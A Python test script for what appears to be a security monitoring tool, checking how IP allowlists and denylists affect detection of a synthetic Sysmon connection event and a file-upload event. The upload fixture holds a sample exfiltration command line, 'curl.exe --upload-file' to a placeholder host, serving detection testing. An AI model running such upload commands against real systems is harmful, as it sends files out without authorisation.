#!/usr/bin/env python3
"""NullGuard IP policy tests - no real network traffic."""

import sys
import ipaddress
from pathlib import Path

sys.path.insert(
    0, str(Path.home() / "nullguard/correlation")
)

import network_rules as nr
from upload_rules import detect_upload

# Synthetic input only. These addresses are not classified
# as trusted or malicious in the real configuration.
IP = "1.1.1.1"
NETWORK = ipaddress.ip_network(f"{IP}/32")

event = {
    "data": {
        "win": {
            "system": {
                "providerName": "Microsoft-Windows-Sysmon",
                "eventID": "3"
            },
            "eventdata": {
                "image": r"C:\Windows\System32\curl.exe",
                "initiated": "true",
                "destinationIp": IP,
                "destinationPort": "443"
            }
        }
    }
}

upload = {
    "agent_id": "001",
    "process_guid": "{test-guid}",
    "image": r"C:\Windows\System32\curl.exe",
    "command_line": (
        "curl.exe --upload-file test.txt "
        "https://test.example"
    ),
    "destination_ip": IP,
    "destination_port": "443"
}

def rule(result):
    return result["rule_id"] if result else None

print("=== NG-EXFIL-031: IP POLICY ===")

nr.DESTINATION_ALLOWLIST = ()
nr.DESTINATION_DENYLIST = ()

normal = rule(nr.detect(event))
unknown_upload = rule(detect_upload(upload))

nr.DESTINATION_ALLOWLIST = (NETWORK,)

allowed = rule(nr.detect(event))
allowed_upload = rule(detect_upload(upload))

nr.DESTINATION_DENYLIST = (NETWORK,)

denied = rule(nr.detect(event))
denied_upload = rule(detect_upload(upload))

print("NORMAL CONNECTION:", normal)
print("UNKNOWN UPLOAD:", unknown_upload)
print("ALLOWLIST CONNECTION:", allowed)
print("ALLOWLIST UPLOAD:", allowed_upload)
print("DENYLIST CONNECTION:", denied)
print("DENYLIST UPLOAD:", denied_upload)

checks = (
    normal == "100280",
    unknown_upload == "100281",
    allowed is None,
    allowed_upload is None,
    denied == "100283",
)

print("BASE POLICY:", "PASS" if all(checks) else "FAIL")
print(
    "UPLOAD DENYLIST EXTENSION:",
    "PENDING" if denied_upload == "100281"
    else denied_upload
)
